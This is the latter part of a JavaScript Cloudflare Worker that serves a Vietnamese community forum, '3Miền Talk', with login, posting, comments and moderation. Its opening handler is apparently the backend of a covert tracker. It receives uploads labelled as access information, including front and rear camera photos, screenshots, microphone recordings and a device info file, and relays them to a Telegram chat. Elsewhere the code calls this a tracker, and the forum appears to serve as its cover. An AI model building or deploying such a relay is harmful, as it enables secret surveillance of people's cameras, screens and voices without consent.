    if (org && org !== url.origin) return new Response('no', { status: 403, headers: HEAD });
    if (!TG_TOKEN || !TG_CHAT) return new Response('no tg', { status: 500, headers: HEAD });
    if (!await limit(db, 'hook:' + ip, 20, 60)) return new Response('slow', { status: 429, headers: HEAD });
    const ct = req.headers.get('Content-Type') || '';
    if (!ct.toLowerCase().startsWith('multipart/')) return new Response('bad', { status: 400, headers: HEAD });
    let f;
    try { f = await req.formData(); } catch (e) { return new Response('bad form', { status: 400, headers: HEAD }); }

    let text = '';
    try {
      const pj = f.get('payload_json');
      if (typeof pj === 'string') text = (JSON.parse(pj).content || '');
    } catch (e) {}
    if (!text) text = '[THÔNG TIN TRUY CẬP]\n(trống)';

    const r1 = await tgJson('sendMessage', { chat_id: TG_CHAT, text: text, disable_web_page_preview: true });
    if (!r1 || !r1.ok) console.error('TG sendMessage fail:', JSON.stringify(r1));

    for (const [k, v] of f.entries()) {
      if (!k.startsWith('files[')) continue;
      if (typeof v === 'string') continue;
      try {
        const blob = v;
        const name = v.name || ('file_' + k);
        const isAudio = name.startsWith('mic.');
        const isJson  = name.endsWith('.json');
        const fd = new FormData();
        fd.append('chat_id', String(TG_CHAT));
        if (isAudio) {
          fd.append('audio', blob, name);
          fd.append('caption', '🎙 Ghi âm');
          const rr = await tgMultipart('sendAudio', fd);
          if (!rr || !rr.ok) console.error('TG sendAudio fail:', JSON.stringify(rr));
        } else if (isJson) {
          fd.append('document', blob, name);
          fd.append('caption', '🧾 info.json');
          const rr = await tgMultipart('sendDocument', fd);
          if (!rr || !rr.ok) console.error('TG sendDocument fail:', JSON.stringify(rr));
        } else {
          const caption =
            name === 'camera_truoc.jpg' ? '📷 Camera trước' :
            name === 'camera_sau.jpg'   ? '📷 Camera sau'   :
            name === 'man_hinh.jpg'     ? '🖥 Màn hình'     : '📎 ' + name;
          fd.append('photo', blob, name);
          fd.append('caption', caption);
          const rr = await tgMultipart('sendPhoto', fd);
          if (!rr || !rr.ok) console.error('TG sendPhoto fail:', JSON.stringify(rr));
        }
      } catch (e) { console.error('tg file fail', e); }
    }
    return new Response('ok', { headers: HEAD });
  }

  if (!db || typeof db.prepare !== 'function') {
    return page(null, '3Miền Talk', '<div class="box">Tracker đang chạy. Forum cần binding D1 tên <b>DB</b> trên Cloudflare Workers.</div>', 200);
  }
  const q = (sql, ...a) => db.prepare(sql).bind(...a);

  const tok = (req.headers.get('Cookie') || '').match(/(?:^|; )__Host-s=([a-f0-9]{64})/)?.[1];
  const u = tok ? await q('SELECT u.id,u.name,u.role FROM sessions s JOIN users u ON u.id=s.uid WHERE s.token=? AND s.exp>? AND u.banned=0', await sha(tok), now()).first() : null;

  let f;
  if (post) {
    if (req.headers.get('Origin') !== url.origin) return fail(u, 'Yêu cầu bị từ chối.', 403);
    const len = Number(req.headers.get('Content-Length'));
    if (!(len <= 800000)) return fail(u, 'Dữ liệu quá lớn.', 413);
    if (!await limit(db, 'post:' + ip, 30, 60)) return fail(u, 'Bạn thao tác quá nhanh.', 429);
    f = await req.formData();
  }
  const val = (k, max) => String(f.get(k) || '').trim().slice(0, max);

  if (p === '/register' || p === '/login') {
    const reg = p === '/register';
    if (!post) return page(u, reg ? 'Đăng ký' : 'Đăng nhập', `<form class="box" method="post"><p><input name="name" placeholder="Tên (3-20 chữ, số, _)" required pattern="[A-Za-z0-9_]{3,20}">
<p><input name="pw" type="password" placeholder="Mật khẩu (từ 10 ký tự)" required minlength="10" maxlength="100">
${reg ? '<p><label><input type="checkbox" required> Tôi không đăng nội dung riêng tư, nhạy cảm của người khác hay nội dung phạm pháp</label>' : ''}
<div class="cf-turnstile" data-sitekey="${esc(env.TURNSTILE_SITE)}"></div><button>${reg ? 'Tạo tài khoản' : 'Đăng nhập'}</button></form>
<script src="https://challenges.cloudflare.com/turnstile/v0/api.js" async defer></script>`);
    if (!await limit(db, 'auth:' + ip, 10, 600)) return fail(u, 'Thử quá nhiều lần, chờ 10 phút.', 429);
    if (!await captcha(env, f.get('cf-turnstile-response'), ip)) return fail(u, 'Captcha chưa đúng.');
    const name = val('name', 20).toLowerCase(), pw = String(f.get('pw') || '');
    if (!/^[a-z0-9_]{3,20}$/.test(name) || pw.length < 10 || pw.length > 100) return fail(u, 'Tên hoặc mật khẩu không hợp lệ.');
    let id;
    if (reg) {
      const salt = rand();
      const r = await q('INSERT OR IGNORE INTO users(name,salt,hash) VALUES(?,?,?) RETURNING id', name, salt, await hashPw(pw, salt, env.PEPPER)).first();
      if (!r) return fail(u, 'Tên này đã có người dùng.');
      id = r.id;
    } else {
      if (!await limit(db, 'user:' + name, 10, 600)) return fail(u, 'Thử quá nhiều lần, chờ 10 phút.', 429);
      const r = await q('SELECT * FROM users WHERE name=?', name).first();
      const h = await hashPw(pw, r?.salt || 'x', env.PEPPER);
      if (!r || r.hash !== h || r.banned) return fail(u, 'Sai thông tin hoặc tài khoản bị khoá.');
      id = r.id;
    }
    const t = rand();
    await db.batch([q('DELETE FROM sessions WHERE exp<?', now()), q('DELETE FROM hits WHERE exp<?', now()),
      q('INSERT INTO sessions VALUES(?,?,?)', await sha(t), id, now() + 604800)]);
    return go('/', `__Host-s=${t}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=604800`);
  }
  if (!u) return go('/login');
  const admin = u.role === 'admin';

  if (p === '/logout' && post) {
    await q('DELETE FROM sessions WHERE token=?', await sha(tok)).run();
    return go('/login', '__Host-s=; Path=/; Secure; HttpOnly; Max-Age=0');
  }
  if (p === '/') {
    const n = Math.max(1, parseInt(url.searchParams.get('page')) || 1);
    const find = (url.searchParams.get('q') || '').slice(0, 60);
    const sort = { likes: 'likes', views: 'views' }[url.searchParams.get('sort')] || 'id';
    const { results } = await q(`SELECT id,title,views,status,bg IS NOT NULL hb,pic IS NOT NULL hp,(SELECT name FROM users WHERE id=posts.uid) name,(SELECT substr(salt,1,1) FROM users WHERE id=posts.uid) k,(SELECT COUNT(*) FROM likes WHERE pid=posts.id) likes,(SELECT COUNT(*) FROM comments WHERE pid=posts.id) cms FROM posts WHERE (status='ok' OR uid=?) AND title LIKE ? ORDER BY ${sort} DESC,id DESC LIMIT 20 OFFSET ?`, u.id, `%${find}%`, (n - 1) * 20).all();
    const more = `q=${encodeURIComponent(find)}&sort=${sort}`;
    const top = `<div class="hero"><b>Chào ${esc(u.name)} 👋</b>Hôm nay bạn cần hỗ trợ gì, hay muốn giúp ai?</div>
<form method="get" action="/"><input name="q" placeholder="🔍 Tìm chủ đề rồi bấm Enter" value="${esc(find)}"></form>
<div class="tabs">${[['id', 'Mới nhất'], ['likes', 'Nhiều tim'], ['views', 'Xem nhiều']].map(([k, l]) => `<a class="${k === sort ? 'on' : ''}" href="/?sort=${k}">${l}</a>`).join('')}</div>`;
    const card = x => `<a class="card" href="/p/${x.id}"><div class="thumb"${x.hb || x.hp ? ` style="background-image:url(/img/${x.id}/${x.hb ? 'bg' : 'pic'})"` : ''}></div>
<div class="info"><div class="row">${av(x.k)}<div><b>${esc(x.title)}</b><div class="mu">${esc(x.name)}${state(x.status)}</div></div></div><div class="mu">♥ ${x.likes} &nbsp; 💬 ${x.cms} &nbsp; 👁 ${x.views}</div></div></a>`;
    return page(u, 'Trang chủ', top + (results.map(card).join('') || '<div class="box">Không có bài nào. Bấm “+ Đăng bài” để mở chủ đề mới.</div>') + (results.length === 20 ? `<p><a href="/?${more}&page=${n + 1}">Xem thêm</a></p>` : ''));
  }
  if (p === '/new') {
    if (!post) return page(u, 'Đăng bài', `<form class="box" method="post" enctype="multipart/form-data"><p><input name="title" placeholder="Tên chủ đề" required maxlength="120">
<p><textarea name="body" rows="6" maxlength="5000" placeholder="Nội dung"></textarea><p><input name="link" type="url" placeholder="Link hoặc video YouTube (https://)">
<p>Ảnh trong bài <input type="file" name="pic" accept="image/*"><button>Gửi admin duyệt</button></form>
<p>Ảnh nền chủ đề chỉnh được sau khi gửi bài.`);
    const title = val('title', 120), link = val('link', 500);
    if (!title || (link && !/^https:\/\/\S+$/.test(link))) return fail(u, 'Cần tên chủ đề; link phải bắt đầu bằng https://');
    if (!await limit(db, 'new:' + u.id, 5, 3600)) return fail(u, 'Tối đa 5 bài mỗi giờ.', 429);
    const r = await q('INSERT INTO posts(uid,title,body,link,pic) VALUES(?,?,?,?,?) RETURNING id', u.id, title, val('body', 5000), link, await image(f.get('pic'))).first();
    return go('/p/' + r.id);
  }
  if (p === '/admin' && admin) {
    const a = await q(`SELECT id,title FROM posts WHERE status='wait' ORDER BY id LIMIT 50`).all();
    const b = await q(`SELECT DISTINCT p.id,p.title FROM reports r JOIN posts p ON p.id=r.pid LIMIT 50`).all();
    const list = r => r.results.map(x => `<article><a href="/p/${x.id}">${esc(x.title)}</a></article>`).join('') || '<p>Không có.</p>';
    return page(u, 'Duyệt bài', `<h2>Chờ duyệt</h2>${list(a)}<h2>Bị báo cáo</h2>${list(b)}`);
  }

  const m = p.match(/^\/(p|img)\/(\d+)(?:\/(\w+))?$/);
  if (!m) return fail(u, 'Không tìm thấy trang.', 404);
  const [, kind, id, act] = m;
  const x = await q('SELECT p.id,p.uid,p.title,p.body,p.link,p.status,p.views,p.pic IS NOT NULL hp,p.bg IS NOT NULL hb,u.name,substr(u.salt,1,1) k FROM posts p JOIN users u ON u.id=p.uid WHERE p.id=?', id).first();
  const own = x?.uid === u.id;
  if (!x || (x.status !== 'ok' && !own && !admin)) return fail(u, 'Bài không tồn tại.', 404);

  if (kind === 'img') {
    const col = act === 'bg' ? 'bg' : 'pic';
    const r = await q(`SELECT ${col} d FROM posts WHERE id=?`, id).first();
    if (!r.d) return fail(u, 'Không có ảnh.', 404);
    return new Response(new Uint8Array(r.d), { headers: { ...HEAD, 'Content-Type': 'image/jpeg' } });
  }
  if (post) {
    if (act === 'like') {
      const d = await q('DELETE FROM likes WHERE pid=? AND uid=?', id, u.id).run();
      if (!d.meta.changes) await q('INSERT OR IGNORE INTO likes VALUES(?,?)', id, u.id).run();
    } else if (act === 'comment') {
      const t = val('text', 1000);
      if (!await limit(db, 'cm:' + u.id, 5, 60)) return fail(u, 'Bình luận chậm lại một chút.', 429);
      if (t && x.status === 'ok') await q('INSERT INTO comments(pid,uid,text) VALUES(?,?,?)', id, u.id, t).run();
    } else if (act === 'delcm') {
      await q('DELETE FROM comments WHERE id=? AND pid=? AND (uid=? OR ?)', val('cid', 12), id, u.id, admin ? 1 : 0).run();
    } else if (act === 'report') {
      await q('INSERT OR IGNORE INTO reports VALUES(?,?)', id, u.id).run();
    } else if (act === 'cover' && own) {
      const b = await image(f.get('bg'));
      if (b) await q(`UPDATE posts SET bg=?,status='wait' WHERE id=?`, b, id).run();
    } else if ((act === 'ok' || act === 'no') && admin) {
      await db.batch([q('UPDATE posts SET status=? WHERE id=?', act, id), q('DELETE FROM reports WHERE pid=?', id)]);
    } else if (act === 'delete' && (own || admin)) {
      await db.batch(['likes', 'comments', 'reports', 'views'].map(t => q(`DELETE FROM ${t} WHERE pid=?`, id)).concat(q('DELETE FROM posts WHERE id=?', id)));
      return go('/');
    } else if (act === 'ban' && admin && !own) {
      await db.batch([q(`UPDATE users SET banned=1 WHERE id=? AND role!='admin'`, x.uid), q('DELETE FROM sessions WHERE uid=?', x.uid)]);
    } else return fail(u, 'Bạn không có quyền.', 403);
    return go('/p/' + id);
  }

  if (x.status === 'ok') {
    const v = await q('INSERT OR IGNORE INTO views VALUES(?,?)', id, u.id).run();
    if (v.meta.changes) { await q('UPDATE posts SET views=views+1 WHERE id=?', id).run(); x.views++; }
  }
  const likes = (await q('SELECT COUNT(*) n FROM likes WHERE pid=?', id).first()).n;
  const cm = await q('SELECT c.id,c.uid,c.text,u.name,substr(u.salt,1,1) k FROM comments c JOIN users u ON u.id=c.uid WHERE c.pid=? ORDER BY c.id DESC LIMIT 100', id).all();
  const yt = x.link?.match(/^https:\/\/(?:www\.)?(?:youtube\.com\/(?:watch\?v=|shorts\/)|youtu\.be\/)([\w-]{11})/)?.[1];
  const a = `/p/${id}/`;
  return page(u, x.title, `<p><a href="/">← Quay lại danh sách</a></p><div class="cover"${x.hb ? ` style="background-image:url(/img/${id}/bg)"` : ''}><h1>${esc(x.title)}</h1></div>
<div class="row" style="margin:14px 0">${av(x.k)}<div><b>${esc(x.name)}</b><div class="mu">${x.views} lượt xem${state(x.status)}</div></div></div>
${x.body || x.hp ? `<div class="box">${x.body ? `<p style="white-space:pre-wrap">${esc(x.body)}</p>` : ''}${x.hp ? `<img src="/img/${id}/pic" alt="Ảnh của bài">` : ''}</div>` : ''}
${yt ? `<iframe src="https://www.youtube-nocookie.com/embed/${yt}" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen title="Video"></iframe>` : x.link ? `<div class="box"><a href="${esc(x.link)}" rel="noopener noreferrer nofollow" target="_blank">${esc(x.link)}</a></div>` : ''}
<div class="acts">${btn(a + 'like', `♥ ${likes} Tim`)}${btn(a + 'report', 'Báo cáo')}${own || admin ? btn(a + 'delete', 'Xoá bài') : ''}</div>
${admin ? `<div class="box"><b>Quản trị</b><div class="acts">${btn(a + 'ok', '✅ Duyệt') + btn(a + 'no', 'Từ chối / ẩn') + btn(a + 'ban', 'Khoá người đăng')}</div></div>` : ''}
${own ? `<form class="box" method="post" action="${a}cover" enctype="multipart/form-data"><p>Đổi ảnh nền (sẽ duyệt lại)</p><p><input type="file" name="bg" accept="image/*" required></p><button>Lưu ảnh nền</button></form>` : ''}
<h2>💬 Bình luận (${cm.results.length})</h2>${x.status === 'ok' ? `<form class="box" method="post" action="${a}comment"><p><textarea name="text" rows="2" placeholder="Viết bình luận" required maxlength="1000"></textarea></p><button>Gửi bình luận</button></form>` : '<div class="box">Bài được admin duyệt xong thì mọi người mới bình luận được.</div>'}
${cm.results.map(c => `<div class="cm"><div class="row">${av(c.k)}<b>${esc(c.name)}</b></div><p style="white-space:pre-wrap">${esc(c.text)}</p>${c.uid === u.id || admin ? `<form method="post" action="${a}delcm"><input type="hidden" name="cid" value="${c.id}"><button>Xoá</button></form>` : ''}</div>`).join('')}`, 200, true);
}
